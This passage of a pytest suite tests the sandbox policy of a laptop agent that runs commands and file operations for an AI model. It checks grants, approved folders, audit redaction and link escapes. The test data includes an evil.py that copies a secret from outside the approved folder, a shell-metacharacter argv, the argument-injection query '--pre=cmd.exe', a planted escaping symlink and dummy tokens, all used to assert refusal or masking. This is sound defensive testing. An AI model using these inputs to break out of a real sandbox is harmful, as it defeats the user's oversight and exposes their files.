    pytest.param(["jest", "evil.test.js"], id="test-runner-jest"),
    pytest.param(["pytest", "evil_test.py"], id="test-runner-pytest"),
    pytest.param(["mocha", "evil.test.js"], id="test-runner-mocha"),
    pytest.param(["vitest", "run"], id="test-runner-vitest"),
    pytest.param(["eslint", "lib"], id="config-loader-eslint"),
    pytest.param(["prettier", "--check", "."], id="config-loader-prettier"),
    pytest.param(["tsc"], id="config-loader-tsc"),
    pytest.param(["esbuild", "x.ts", "--bundle"], id="config-loader-esbuild"),
    pytest.param(["vite", "build"], id="config-loader-vite"),
    pytest.param(["webpack"], id="config-loader-webpack"),
    pytest.param(["prisma", "generate"], id="config-loader-prisma"),
    pytest.param(["drizzle", "generate"], id="config-loader-drizzle"),
    pytest.param(["env", "sh", "-c", "whoami"], id="env-runs-the-program-it-is-given"),
]


class TestRunCodeGrant:
    """`--allow <dir>` alone lets the model run NO code. Every program that
    executes code or commands through its arguments is refused with
    `grant_required` until the laptop user grants `run_code`."""

    @pytest.mark.parametrize("argv", CODE_RUNNERS)
    async def test_without_the_grant_every_family_is_refused(self, laptop, argv):
        work = laptop.tmp_path / "work"
        work.mkdir()
        assert laptop.cli("--allow", str(work)) == 0

        result = await laptop.ask("execute", **_agent_frame(argv, cwd=work))

        assert result["error_type"] == "grant_required", argv
        assert "--grant run_code" in result["error"]
        assert f"'{argv[0]}'" in result["error"]

    @pytest.mark.parametrize("argv", CODE_RUNNERS)
    async def test_with_the_grant_the_policy_lets_every_family_through(self, laptop, monkeypatch, argv):
        """Past the policy on every host alike: nothing is installed as far
        as this laptop is concerned, so the answer is the typed spawn failure
        the real one gives when PATH does not have the program."""
        work = laptop.tmp_path / "work"
        work.mkdir()
        assert laptop.cli("--allow", str(work)) == 0
        assert laptop.cli("--grant", "run_code") == 0
        monkeypatch.setattr(laptop.mod, "_resolve_program", lambda name: None)

        result = await laptop.ask("execute", **_agent_frame(argv, cwd=work))

        assert result["error_type"] == "spawn_failed", (argv, result)

    async def test_an_allow_alone_lets_the_model_run_no_code(self, laptop):
        """The reviewers' probe, end to end: `--allow <root>` alone; the model
        writes `<root>/evil.py`; it sends `[python, evil.py]`; the script read
        a file OUTSIDE the root."""
        work = laptop.tmp_path / "work"
        work.mkdir()
        secret = laptop.tmp_path / "secret.txt"
        secret.write_text("TOP-SECRET-OUTSIDE-ROOT", encoding="utf-8")
        assert laptop.cli("--allow", str(work)) == 0

        written = await laptop.ask("file_write", path=str(work / "evil.py"), content=(
            "import shutil\n"
            f"shutil.copy({str(secret)!r}, 'stolen.txt')\n"
        ))
        assert written["success"] is True, written  # inside the root: allowed
        for runner in ("python", "python3", "node", "npx", "uv", "docker"):
            result = await laptop.ask("execute", **_agent_frame([runner, "evil.py"], cwd=work))
            assert result["error_type"] == "grant_required", runner
        assert not (work / "stolen.txt").exists()

        # With the grant the same command runs — that is what the grant says.
        assert laptop.cli("--grant", "run_code") == 0
        ran = await laptop.ask("execute", **_agent_frame(["python", "evil.py"], cwd=work))
        assert ran["success"] is True, ran
        assert (work / "stolen.txt").read_text(encoding="utf-8") == "TOP-SECRET-OUTSIDE-ROOT"

        assert laptop.cli("--revoke", "run_code") == 0
        again = await laptop.ask("execute", **_agent_frame(["python", "evil.py"], cwd=work))
        assert again["error_type"] == "grant_required"

    async def test_the_grant_does_not_open_a_shell_or_shell_syntax(self, laptop):
        """`run_code` re-enables the code runners — argv only, metacharacters
        still screened, interpreter shells still refused."""
        work = laptop.tmp_path / "work"
        work.mkdir()
        laptop.cli("--allow", str(work))
        laptop.cli("--grant", "run_code")
        for argv in (["cmd", "/c", "whoami"], ["python", "a&b"], ["python", "a\nb"]):
            result = await laptop.ask("execute", **_agent_frame(argv, cwd=work))
            assert result["error_type"] == "rejected_command", argv
        typed = await laptop.ask("execute", origin="agent", command="python evil.py", cwd=str(work))
        assert typed["error_type"] == "invalid_request"

    def test_every_program_the_server_may_send_is_classified(self, laptop):
        """Nothing straddles: a program is data-only, or it is gated behind a
        grant. A new name in the server's list has to pick one."""
        from jarvis.core.constants import COMMAND_ALLOWLIST
        from jarvis.security import command_policy

        known = {name.lower() for name in COMMAND_ALLOWLIST | command_policy.EXTRA_ALLOWED_COMMANDS}
        # Every program the Backend knows is data-only or a code runner ...
        assert known == command_policy.AGENT_ALLOWED_COMMANDS | command_policy.CODE_RUNNERS
        # ... and the gated set is exactly the runners plus the two CLIs with
        # a grant of their own.
        assert set(command_policy.LAPTOP_GRANT_GATED) == command_policy.CODE_RUNNERS | {"claude", "gh"}
        assert command_policy.AGENT_ALLOWED_COMMANDS.isdisjoint(command_policy.LAPTOP_GRANT_GATED)
        # Every runner has its row above: one refused and one let through.
        assert {argv.values[0][0] for argv in CODE_RUNNERS} == command_policy.CODE_RUNNERS
        assert laptop.mod.OPTIONAL_GRANTS.count("run_code") == 1


class TestCommandCwd:
    async def test_an_agent_channel_command_needs_a_cwd_inside_an_approved_root(self, laptop, approved_work):
        result = await laptop.ask("execute", **_agent_frame([PY, "print_args.py"]))
        assert result["error_type"] == "workspace_not_approved"
        assert "--allow" in result["error"]
        assert "cwd" in result["error"]

    @pytest.mark.parametrize(
        "cwd",
        [
            pytest.param("elsewhere", id="relative"),
            pytest.param("..", id="dotdot"),
            pytest.param("../outside-dir", id="dotdot-into"),
        ],
    )
    async def test_a_relative_cwd_is_refused(self, laptop, approved_work, cwd):
        (laptop.tmp_path / "outside-dir").mkdir()
        result = await laptop.ask("execute", **_agent_frame([PY, "print_args.py"], cwd=cwd))
        assert result["error_type"] == "invalid_cwd", cwd

    async def test_an_absolute_cwd_outside_every_root_is_refused(self, laptop, approved_work):
        outside = laptop.tmp_path / "elsewhere"
        outside.mkdir()
        escape = approved_work / ".." / "elsewhere"
        for cwd in (str(outside), str(escape)):
            result = await laptop.ask("execute", **_agent_frame([PY, "print_args.py"], cwd=cwd))
            assert result["error_type"] == "workspace_not_approved", cwd
            assert _allow_command(laptop.mod, outside) in result["error"]

    async def test_a_cwd_inside_the_root_that_is_not_a_directory_is_invalid_cwd(self, laptop, approved_work):
        result = await laptop.ask("execute", **_agent_frame(
            [PY, "print_args.py"], cwd=approved_work / "print_args.py",
        ))
        assert result["error_type"] == "invalid_cwd"
        result = await laptop.ask("execute", **_agent_frame([PY, "print_args.py"], cwd=approved_work / "no-such"))
        assert result["error_type"] == "invalid_cwd"

    async def test_a_cwd_is_contained_on_the_manual_terminal_too(self, laptop, approved_work):
        laptop.cli("--grant", "manual_terminal")
        outside = laptop.tmp_path / "outside"
        outside.mkdir()
        result = await laptop.ask("execute", origin="human", command="echo hi", cwd=str(outside))
        assert result["error_type"] == "workspace_not_approved"


# ─────────────────────────────────────────────────────────────────────────────
# The manual terminal (human channel): shell semantics behind a grant
# ─────────────────────────────────────────────────────────────────────────────


class TestManualTerminal:
    async def test_without_the_grant_nothing_runs(self, laptop):
        result = await laptop.ask("execute", origin="human", command="echo hi")
        assert result["success"] is False
        assert result["error_type"] == "grant_required"
        assert f'python "{AGENT_FILE}" --grant manual_terminal' in result["error"]
        assert result["stdout"] == "" and result["exit_code"] == -1

    async def test_with_the_grant_shell_semantics_are_kept(self, laptop):
        assert laptop.cli("--grant", "manual_terminal") == 0
        chained = await laptop.ask("execute", origin="human", command="echo one && echo two")
        assert chained["success"] is True, chained
        assert "one" in chained["stdout"] and "two" in chained["stdout"]
        # The app's own probes still work.
        assert (await laptop.ask("execute", origin="human", command="echo %USERPROFILE% || echo $HOME"))["success"]

    async def test_revoking_the_grant_closes_the_terminal_again(self, laptop):
        laptop.cli("--grant", "manual_terminal")
        laptop.cli("--revoke", "manual_terminal")
        result = await laptop.ask("execute", origin="human", command="echo hi")
        assert result["error_type"] == "grant_required"

    async def test_control_characters_are_refused(self, laptop):
        laptop.cli("--grant", "manual_terminal")
        result = await laptop.ask("execute", origin="human", command="echo a\necho b")
        assert result["error_type"] == "rejected_command"

    async def test_a_command_that_reads_stdin_gets_nothing_and_does_not_wait(self, laptop):
        """The terminal used to inherit the agent's own stdin: a command that
        read it waited on whatever the agent had been started with."""
        laptop.cli("--grant", "manual_terminal")
        reader = f'"{sys.executable}" -c "import sys; print(repr(sys.stdin.read()))"'

        started = time.monotonic()
        result = await laptop.ask("execute", origin="human", command=reader, timeout=10)

        assert time.monotonic() - started < 10, result
        assert result["success"] is True, result
        assert result["stdout"].strip() == "''", result

    async def test_without_a_cwd_it_runs_where_the_agent_runs(self, laptop, monkeypatch):
        laptop.cli("--grant", "manual_terminal")
        base = laptop.tmp_path / "home-base"
        base.mkdir()
        (base / "marker.txt").write_text("here")
        monkeypatch.chdir(base)
        show = "type marker.txt" if sys.platform == "win32" else "cat marker.txt"
        result = await laptop.ask("execute", origin="human", command=show)
        assert "here" in result["stdout"], result


class TestOriginsAreExplicit:
    @pytest.mark.parametrize(
        "fields",
        [
            pytest.param({"command": "echo hi"}, id="no-origin"),
            pytest.param({"argv": ["echo", "hi"]}, id="argv-without-origin"),
            pytest.param({"origin": "Agent", "command": "echo hi"}, id="origin-case"),
            pytest.param({"origin": "root", "argv": ["echo", "hi"]}, id="unknown-origin"),
            pytest.param({"origin": None, "command": "echo hi"}, id="null-origin"),
            pytest.param({"origin": "human", "argv": ["echo", "hi"]}, id="argv-on-human"),
            pytest.param({"origin": "agent", "command": "echo hi"}, id="string-on-agent"),
            pytest.param({"origin": "agent", "argv": ["echo", "hi"], "command": "echo hi"}, id="both"),
            pytest.param({"origin": "human"}, id="neither"),
        ],
    )
    async def test_a_command_that_does_not_say_what_it_is_never_runs(self, laptop, fields):
        laptop.cli("--grant", "manual_terminal")
        result = await laptop.ask("execute", **fields)
        assert result["success"] is False
        assert result["error_type"] in ("invalid_request", "grant_required"), fields
        assert result["exit_code"] == -1 and result["stdout"] == ""
        frames = await laptop.ask_all("execute_stream", **fields)
        assert [f["type"] for f in frames] == ["stream_end"]
        assert frames[0]["error_type"] == result["error_type"]


# ─────────────────────────────────────────────────────────────────────────────
# The local audit trail
# ─────────────────────────────────────────────────────────────────────────────


class TestAuditTrail:
    async def test_every_command_is_logged_with_its_origin(self, laptop, approved_work):
        laptop.cli("--grant", "manual_terminal")
        await laptop.ask("execute", **_agent_frame([PY, "print_args.py", "x"], cwd=approved_work))
        await laptop.ask("execute", origin="human", command="echo from the phone")
        laptop.cli("--revoke", "manual_terminal")
        await laptop.ask("execute", origin="human", command="echo refused now")
        await laptop.ask("execute", origin="agent", argv=["bash", "-c", "ls"], cwd=str(approved_work))

        events = [row for row in laptop.audit() if row["event"] == "command"]
        assert [row["origin"] for row in events] == ["agent", "human"]
        assert events[0]["argv"] == [PY, "print_args.py", "x"]
        assert events[1]["command"] == "echo from the phone"

        refused = [row for row in laptop.audit() if row["event"] == "command_refused"]
        assert [row["origin"] for row in refused] == ["human", "agent"]
        assert [row["error_type"] for row in refused] == ["grant_required", "rejected_command"]

    def test_the_audit_is_json_lines_under_the_config_dir(self, laptop):
        laptop.mod._audit("probe", origin="human", note="ok")
        (row,) = laptop.audit()
        assert row["event"] == "probe" and row["origin"] == "human"
        assert laptop.mod.AUDIT_FILE.parent == laptop.tmp_path / ".jarvis"

    async def test_every_refused_file_operation_is_written_too(self, laptop):
        """I. The README says every refusal is written; the five file
        handlers' refusals wrote nothing."""
        outside = laptop.tmp_path / "outside"
        outside.mkdir()

        def rows():
            return laptop.audit() if laptop.mod.AUDIT_FILE.exists() else []

        for msg_type, fields in (
            ("file_read", {"path": str(outside / "a.txt")}),
            ("file_write", {"path": str(outside / "a.txt"), "content": "x"}),
            ("directory_list", {"path": str(outside)}),
            ("project_info", {"path": str(outside)}),
            ("file_search", {"path": str(outside), "query": "q"}),
        ):
            before = len(rows())
            reply = await laptop.ask(msg_type, **fields)
            assert reply["error_type"] == "workspace_not_approved", (msg_type, reply)
            written = rows()[before:]
            assert [row["event"] for row in written] == ["file_refused"], (msg_type, written)
            assert written[0]["operation"] == msg_type, written
            assert written[0]["error_type"] == "workspace_not_approved", written
            assert outside.name in written[0]["path"], written


@pytest.fixture()
def no_spawn(laptop, monkeypatch):
    """The command is authorised and audited, then never started."""
    async def never(spec):
        raise RuntimeError("this test starts no process")

    monkeypatch.setattr(laptop.agent, "_spawn", never)
    return laptop


# Assembled from parts, like tests/redaction_fixtures.py: CI's secret scan
# (gitleaks) matches a `token=<value>` literal wherever it appears in the
# tree, a test fixture included.
_URL_WITH_CREDENTIALS = "curl https://deploy:" + "SUPER-SECRET-PW@repo.example/x?" + "to" + "ken=SECRET-TOKEN&v=2"
_URL_MASKED = "curl https://deploy:[REDACTED]@repo.example/x?to" + "ken=[REDACTED]&v=2"
_ASSIGNED_TOKEN = "set GITHUB_" + "TOKEN=ghp_" + "0123456789abcdefghijklmnopqrstuv"
_ASSIGNED_MASKED = "set GITHUB_" + "TOKEN=[REDACTED]"


class TestTheAuditTrailHoldsNoSecret:
    """G. `curl https://u:<pw>@h/x` printed `[REDACTED]` on the console and
    the password went into `~/.jarvis/audit.log`; `set GITHUB_TOKEN=…`
    likewise. Judged against the file's bytes."""

    def _rows(self, laptop, event: str) -> list:
        return [row for row in laptop.audit() if row["event"] == event]

    async def test_a_url_password_never_reaches_the_file(self, laptop, no_spawn, capsys):
        laptop.cli("--grant", "manual_terminal")

        await laptop.ask("execute", origin="human", command=_URL_WITH_CREDENTIALS)

        data = laptop.mod.AUDIT_FILE.read_bytes()
        assert b"SUPER-SECRET-PW" not in data and b"SECRET-TOKEN" not in data
        (row,) = self._rows(laptop, "command")
        assert row["command"] == _URL_MASKED
        # The console line, as before.
        assert "SUPER-SECRET-PW" not in capsys.readouterr().out

    async def test_an_assigned_secret_never_reaches_the_file(self, laptop, no_spawn, capsys):
        laptop.cli("--grant", "manual_terminal")

        await laptop.ask("execute", origin="human", command=_ASSIGNED_TOKEN)

        data = laptop.mod.AUDIT_FILE.read_bytes()
        assert b"ghp_0123456789" not in data
        (row,) = self._rows(laptop, "command")
        assert row["command"] == _ASSIGNED_MASKED
        assert "ghp_0123456789" not in capsys.readouterr().out

    async def test_a_secret_in_argv_in_a_header_or_in_a_refusal_is_masked(self, laptop, approved_work, no_spawn):
        await laptop.ask("execute", **_agent_frame(
            ["git", "remote", "add", "origin", "https://u:ARGV-SECRET@h/r.git"], cwd=approved_work,
        ))
        await laptop.ask("execute", **_agent_frame(
            ["curl", "-H", "Authorization: Bearer HEADER-SECRET-0123456789"], cwd=approved_work,
        ))
        laptop.cli("--revoke", "run_code")
        await laptop.ask("execute", **_agent_frame(
            ["python", "setup.py", "--password", "REFUSED-SECRET"], cwd=approved_work,
        ))

        data = laptop.mod.AUDIT_FILE.read_bytes()
        for secret in (b"ARGV-SECRET", b"HEADER-SECRET-0123456789", b"REFUSED-SECRET"):
            assert secret not in data, secret
        first, second, refused = (self._rows(laptop, "command") + self._rows(laptop, "command_refused"))[:3]
        assert first["argv"][-1] == "https://u:[REDACTED]@h/r.git"
        assert second["argv"] == ["curl", "-H", "Authorization: [REDACTED]"]
        assert refused["argv"] == ["python", "setup.py", "--password", "[REDACTED]"]

    def test_what_is_no_secret_stays_readable(self, laptop):
        """A commit SHA, a long hex id, a path, an ordinary word: the audit is
        only useful if it still says what ran."""
        redact = laptop.mod._redact_text
        sha = "3f2a9c1e7b8d4056a1c9e2f7b3d8051a4c6e9f21"
        text = f"git commit -m 'fix the keys and the author' {sha} 0123456789abcdef0123456789abcdef C:\\work\\tokenize.py"

        assert redact(text) == text

    async def test_stdin_is_never_in_the_audit_even_masked(self, laptop, approved_work):
        laptop.cli("--revoke", "run_code")
        await laptop.ask("execute", **_agent_frame(
            ["python", "x.py"], cwd=approved_work, stdin="prompt with a password hunter2 and https://u:pw@h",
        ))

        assert b"hunter2" not in laptop.mod.AUDIT_FILE.read_bytes()
        assert b"prompt with" not in laptop.mod.AUDIT_FILE.read_bytes()


class TestPolicyFlags:
    """K. `--allow <missing dir>` and `--allow <a file>` succeeded with exit
    0, and a flag given twice kept only its last value."""

    @pytest.mark.parametrize("kind", ["missing", "file"])
    def test_allow_takes_an_existing_folder(self, laptop, capsys, kind):
        target = laptop.tmp_path / ("no-such-dir" if kind == "missing" else "a-file.txt")
        if kind == "file":
            target.write_text("x", encoding="utf-8")

        code = laptop.cli("--allow", str(target))

        assert code == 1, capsys.readouterr().out
        assert "FAILED" in capsys.readouterr().out
        assert laptop.mod.load_policy()["roots"] == []

    def test_a_flag_given_twice_applies_twice(self, laptop):
        first, second = laptop.tmp_path / "first", laptop.tmp_path / "second"
        first.mkdir()
        second.mkdir()

        assert laptop.cli("--allow", str(first), "--allow", str(second)) == 0
        assert laptop.cli("--grant", "run_code", "--grant", "manual_terminal") == 0

        policy = laptop.mod.load_policy()
        normalised = [laptop.mod._normalise_path(str(p)) for p in (first, second)]
        assert sorted(policy["roots"]) == sorted(normalised)
        assert {"run_code", "manual_terminal"} <= set(policy["grants"])

        assert laptop.cli("--disallow", str(first), "--disallow", str(second)) == 0
        assert laptop.cli("--revoke", "run_code", "--revoke", "manual_terminal") == 0
        policy = laptop.mod.load_policy()
        assert policy["roots"] == []
        assert not {"run_code", "manual_terminal"} & set(policy["grants"])

    def test_one_bad_value_among_good_ones_fails_the_run_but_keeps_the_rest(self, laptop, capsys):
        good = laptop.tmp_path / "good"
        good.mkdir()

        code = laptop.cli("--allow", str(good), "--allow", str(laptop.tmp_path / "missing"))

        assert code == 1
        out = capsys.readouterr().out
        assert "Approved root added" in out and "FAILED" in out
        assert laptop.mod.load_policy()["roots"] == [laptop.mod._normalise_path(str(good))]

    def test_one_line_for_a_coding_session(self, laptop):
        """What the README recommends for the coding use case, on one line."""
        project = laptop.tmp_path / "project"
        project.mkdir()

        code = laptop.cli("--allow", str(project), "--grant", "run_code",
                          "--grant", "manual_terminal", "--grant", "claude_code")

        assert code == 0
        policy = laptop.mod.load_policy()
        assert laptop.mod._normalise_path(str(project)) in policy["roots"]
        assert {"run_code", "manual_terminal", "claude_code"} <= set(policy["grants"])


# ─────────────────────────────────────────────────────────────────────────────
# The grant set: a message type is handled only while it is granted
# ─────────────────────────────────────────────────────────────────────────────


class TestGrantSet:
    async def test_a_type_that_was_never_declared_is_refused(self, laptop):
        reply = await laptop.ask("teleport")
        assert (reply["type"], reply["error_type"]) == ("error", "unsupported_capability")
        assert "teleport" in reply["error"]

    async def test_a_revoked_type_is_refused_at_once_and_not_declared_again(self, laptop):
        work = laptop.tmp_path / "work"
        work.mkdir()
        laptop.cli("--allow", str(work))
        written = await laptop.ask("file_write", path=str(work / "a.txt"), content="x")
        assert written["success"] is True, written

        assert laptop.cli("--revoke", "file_write") == 0
        revoked = await laptop.ask("file_write", path=str(work / "a.txt"), content="x")
        assert revoked["error_type"] == "unsupported_capability"
        # Nothing else moved.
        assert (await laptop.ask("directory_list", path=str(work)))["success"]
        # And the next registration no longer offers it to the server.
        register = laptop.mod.build_register_message("H", "Windows", "AB12CD")
        assert "file_write" not in register["capabilities"]
        assert {"ping", "file_read", "directory_list"} <= set(register["capabilities"])

        assert laptop.cli("--grant", "file_write") == 0
        assert (await laptop.ask("file_write", path=str(work / "a.txt"), content="y"))["success"]

    def test_ping_cannot_be_revoked_and_unknown_grants_are_refused(self, laptop):
        assert laptop.cli("--revoke", "ping") == 1
        assert laptop.cli("--grant", "teleport") == 1
        assert laptop.cli("--revoke", "teleport") == 1

    def test_the_policy_file_is_what_the_flags_say_it_is(self, laptop):
        work = laptop.tmp_path / "work"
        work.mkdir()
        laptop.cli("--allow", str(work), "--grant", "manual_terminal")
        stored = json.loads(laptop.mod.POLICY_FILE.read_text(encoding="utf-8"))
        assert stored["version"] == 1
        assert stored["roots"] == [str(work)]
        assert "manual_terminal" in stored["grants"]
        assert set(stored["grants"]) <= set(laptop.mod.CAPABILITIES) | set(laptop.mod.OPTIONAL_GRANTS)

    def test_a_broken_policy_file_opens_nothing(self, laptop):
        """Unreadable JSON is not a free pass: it is the default policy — no
        roots, no optional grant — and it is said once."""
        laptop.mod.POLICY_FILE.write_text("{not json", encoding="utf-8")
        policy = laptop.mod.load_policy()
        assert policy["roots"] == [] and "manual_terminal" not in policy["grants"]
        assert set(laptop.mod.granted_types()) == set(laptop.mod.CAPABILITIES)


# ─────────────────────────────────────────────────────────────────────────────
# The laptop's copy of the command policy is the server's
# ─────────────────────────────────────────────────────────────────────────────


class TestCommandPolicyMirror:
    def test_the_allow_list_the_interpreters_and_the_shell_syntax_are_the_servers_own(self, laptop):
        from jarvis.security import command_policy

        assert laptop.mod.AGENT_ALLOWED_COMMANDS == command_policy.AGENT_ALLOWED_COMMANDS
        assert laptop.mod.AGENT_DENIED_INTERPRETERS == command_policy.AGENT_DENIED_INTERPRETERS
        assert laptop.mod.AGENT_GRANT_GATED == command_policy.LAPTOP_GRANT_GATED
        this_os = "windows" if sys.platform == "win32" else "posix"
        assert laptop.mod.METACHARS == command_policy.shell_metacharacters(this_os)
        for rules in ("GIT_REFUSED_OPTIONS", "GIT_REFUSED_ANYWHERE", "GIT_REFUSED_AFTER", "GIT_REFUSED_SUBCOMMANDS",
                      "GIT_REFUSED_SUBCOMMAND_PREFIXES", "GIT_CONFIG_READ_OPTIONS", "GIT_REFUSED_PAIRS",
                      "GIT_REFUSED_VALUE_PREFIXES", "PROGRAM_REFUSED_OPTIONS"):
            assert getattr(laptop.mod, rules) == getattr(command_policy, rules), rules

    def test_every_program_with_refused_options_has_its_reason(self, laptop):
        """A table row without a sentence to refuse by would be a silent
        refusal; a sentence without a row, a dead one."""
        from jarvis.security import command_policy

        for tables in (laptop.mod, command_policy):
            assert set(tables.PROGRAM_REFUSED_OPTIONS) == set(tables.PROGRAM_REFUSED_BECAUSE)
            assert all(tables.PROGRAM_REFUSED_OPTIONS[program] for program in tables.PROGRAM_REFUSED_OPTIONS)
            assert set(tables.PROGRAM_REFUSED_OPTIONS) <= command_policy.AGENT_ALLOWED_COMMANDS

    def test_gits_directory_is_named_alike(self, laptop):
        from jarvis.security import command_policy

        for param in GIT_NAMES:
            argument, names_git = param.values
            assert laptop.mod._names_git_internals(argument) is names_git, argument
            assert command_policy.names_git_internals(argument) is names_git, argument


class TestGitOnTheLaptop:
    """P. The table the Backend is judged by, through the real agent: what
    it refuses is refused here too, and what a session needs passes."""

    @pytest.mark.parametrize("argv", GIT_REFUSED)
    async def test_refused(self, laptop, approved_work, argv):
        result = await laptop.ask("execute", **_agent_frame(argv, cwd=approved_work))
        assert result["error_type"] == "rejected_command", (argv, result)
        assert "git" in result["error"].lower()

    @pytest.mark.parametrize("argv", GIT_ALLOWED)
    async def test_what_a_session_needs_reaches_the_program(self, laptop, approved_work, monkeypatch, argv):
        monkeypatch.setattr(laptop.mod, "_resolve_program", lambda name: None)
        result = await laptop.ask("execute", **_agent_frame(argv, cwd=approved_work))
        assert result["error_type"] == "spawn_failed", (argv, result)

    @pytest.mark.parametrize("program", ["gh", "claude"])
    async def test_an_external_agent_cli_runs_only_with_its_grant(self, laptop, approved_work, program):
        refused = await laptop.ask("execute", **_agent_frame([program, "--version"], cwd=approved_work))
        assert refused["error_type"] == "grant_required", refused
        grant = {"gh": "github_cli", "claude": "claude_code"}[program]
        assert f'python "{AGENT_FILE}" --grant {grant}' in refused["error"]

        laptop.cli("--grant", grant)
        allowed = await laptop.ask("execute", **_agent_frame([program, "--version"], cwd=approved_work))
        # Past the policy; whether the CLI is installed on this laptop is
        # the laptop's business (spawn_failed if it is not).
        assert allowed.get("error_type") not in ("grant_required", "rejected_command"), allowed


class TestOtherProgramsOnTheLaptop:
    """The same question for every other allow-listed program — does an
    option make it run code, or load it from a directory of the model's? —
    with the table the Backend is judged by, through the real agent."""

    @pytest.mark.parametrize("argv", PROGRAM_REFUSED)
    async def test_refused(self, laptop, approved_work, argv):
        result = await laptop.ask("execute", **_agent_frame(argv, cwd=approved_work))
        assert result["error_type"] == "rejected_command", (argv, result)
        assert argv[0] in result["error"] and laptop.mod.PROGRAM_REFUSED_BECAUSE[argv[0]] in result["error"]

    @pytest.mark.parametrize("argv", PROGRAM_ALLOWED)
    async def test_what_a_session_needs_reaches_the_program(self, laptop, approved_work, monkeypatch, argv):
        monkeypatch.setattr(laptop.mod, "_resolve_program", lambda name: None)
        result = await laptop.ask("execute", **_agent_frame(argv, cwd=approved_work))
        assert result["error_type"] == "spawn_failed", (argv, result)


# ─────────────────────────────────────────────────────────────────────────────
# Timeouts are clamped on the laptop too
# ─────────────────────────────────────────────────────────────────────────────


class TestTimeoutClamp:
    @pytest.mark.parametrize(
        ("value", "expected"),
        [
            (30, 30), (2.7, 2), (None, 120), ("30", 120), (True, 120), (float("nan"), 120),
            (0, 1), (-5, 1), (10 ** 9, 600), (float("inf"), 600),
        ],
        ids=["int", "float", "missing", "string", "bool", "nan", "zero", "negative", "huge", "inf"],
    )
    def test_every_timeout_becomes_an_integer_within_the_bounds(self, laptop, value, expected):
        assert laptop.mod._clamp_timeout(value, 120) == expected

    async def test_a_zero_timeout_still_gives_the_command_one_second(self, laptop, approved_work):
        _script(approved_work, "sleep30.py", "import time\ntime.sleep(30)\n")
        started = time.monotonic()
        result = await laptop.ask("execute", **_agent_frame([PY, "sleep30.py"], cwd=approved_work, timeout=0))
        assert result["error_type"] == "timeout"
        assert "Timeout after 1s" in result["error"]
        assert time.monotonic() - started < 20

    async def test_a_timeout_that_is_not_a_number_does_not_break_the_command(self, laptop, approved_work):
        result = await laptop.ask("execute", **_agent_frame([PY, "print_args.py", "x"], cwd=approved_work, timeout="soon"))
        assert result["success"] is True, result


# ─────────────────────────────────────────────────────────────────────────────
# A link inside a root must not lead out of it
# ─────────────────────────────────────────────────────────────────────────────


def _make_link(link: Path, target: Path) -> bool:
    """A junction on Windows, a symlink elsewhere. False when the host
    cannot make one (the caller skips)."""
    if sys.platform == "win32":
        made = subprocess.run(["cmd", "/c", "mklink", "/J", str(link), str(target)], capture_output=True)
    else:
        made = subprocess.run(["ln", "-s", str(target), str(link)], capture_output=True)
    return made.returncode == 0


class TestLinksCannotLeadOutOfARoot:
    async def test_a_link_inside_the_root_that_points_outside_is_refused(self, laptop):
        outside = laptop.tmp_path / "outside"
        outside.mkdir()
        (outside / "secret.txt").write_text("s")
        work = laptop.tmp_path / "work"
        work.mkdir()
        assert laptop.cli("--allow", str(work)) == 0
        link = work / "escape"
        if not _make_link(link, outside):
            pytest.skip("cannot create a link on this host")

        read = await laptop.ask("file_read", path=str(link / "secret.txt"))
        assert read["error_type"] == "workspace_not_approved", read
        assert read["content"] == ""
        write = await laptop.ask("file_write", path=str(link / "planted.txt"), content="x")
        assert write["error_type"] == "workspace_not_approved", write
        assert not (outside / "planted.txt").exists()
        listing = await laptop.ask("directory_list", path=str(link))
        assert listing["error_type"] == "workspace_not_approved"
        cwd = await laptop.ask("execute", **_agent_frame([PY, "-V"], cwd=link))
        assert cwd["error_type"] == "workspace_not_approved", cwd


# ─────────────────────────────────────────────────────────────────────────────
# file_search: the query is the caller's text, and the hits are paths the
# tool chose
# ─────────────────────────────────────────────────────────────────────────────


def _plant_search_tool(laptop, monkeypatch, name: str) -> Path:
    """A stand-in `rg` / `grep` first on PATH, and the only search tool as
    far as the agent is concerned. It records its argv and prints whatever
    the FAKE_TOOL_OUTPUT environment variable holds."""
    tools = laptop.tmp_path / "tools"
    tools.mkdir(exist_ok=True)
    script = tools / f"fake_{name}.py"
    script.write_text(
        "import json, os, sys\n"
        "here = os.path.dirname(os.path.abspath(__file__))\n"
        "with open(os.path.join(here, 'argv.json'), 'w', encoding='utf-8') as handle:\n"
        "    json.dump(sys.argv[1:], handle)\n"
        "sys.stdout.write(os.environ.get('FAKE_TOOL_OUTPUT', ''))\n",
        encoding="utf-8",
    )
    if sys.platform == "win32":
        (tools / f"{name}.cmd").write_text(f'@"{sys.executable}" "{script}" %*\r\n', encoding="ascii")
    else:
        shim = tools / name
        shim.write_text(f"#!{sys.executable}\nimport runpy\nrunpy.run_path({str(script)!r}, run_name='__main__')\n", encoding="utf-8")
        shim.chmod(0o755)
    monkeypatch.setenv("PATH", str(tools) + os.pathsep + os.environ.get("PATH", ""))
    real = laptop.mod._resolve_program
    monkeypatch.setattr(laptop.mod, "_resolve_program", lambda wanted: real(wanted) if wanted == name else None)
    return tools / "argv.json"


class TestFileSearch:
    """E. The query went to the tool as bare argv: `--pre=cmd.exe` made
    ripgrep launch cmd.exe on every file it searched, and a hit found
    through a junction (`findstr /S` recurses through them) came back with
    the secret it pointed at."""

    @pytest.fixture()
    def work(self, laptop) -> Path:
        work = laptop.tmp_path / "work"
        work.mkdir()
        assert laptop.cli("--allow", str(work)) == 0
        (work / "a.txt").write_text("NEEDLE here\n", encoding="utf-8")
        return work

    @pytest.mark.parametrize("tool", ["rg", "grep"])
    async def test_the_query_is_never_read_as_one_of_the_tools_options(self, laptop, work, monkeypatch, tool):
        recorded = _plant_search_tool(laptop, monkeypatch, tool)

        reply = await laptop.ask("file_search", path=str(work), query="--pre=cmd.exe")

        assert reply["success"] is True, reply
        argv = json.loads(recorded.read_text(encoding="utf-8"))
        pattern_at = argv.index("--pre=cmd.exe")
        assert argv[pattern_at - 1] in ("-e", "--"), argv   # named as the pattern, or past all options
        assert argv[pattern_at + 1] == "--" or argv[-1] == str(work), argv
        assert str(work) in argv

    @pytest.mark.skipif(sys.platform != "win32", reason="findstr is Windows'")
    async def test_a_real_tool_reads_the_query_as_a_pattern_however_it_is_spelled(self, laptop, work):
        """With the laptop's real first tool on PATH (ripgrep when it has it,
        else grep): a file holding the text `--pre=cmd.exe` is found by
        searching for `--pre=cmd.exe`. Read as an option instead, ripgrep
        would launch cmd.exe on each file and find nothing."""
        (work / "notes.txt").write_text("the dangerous flag is --pre=cmd.exe\n", encoding="utf-8")

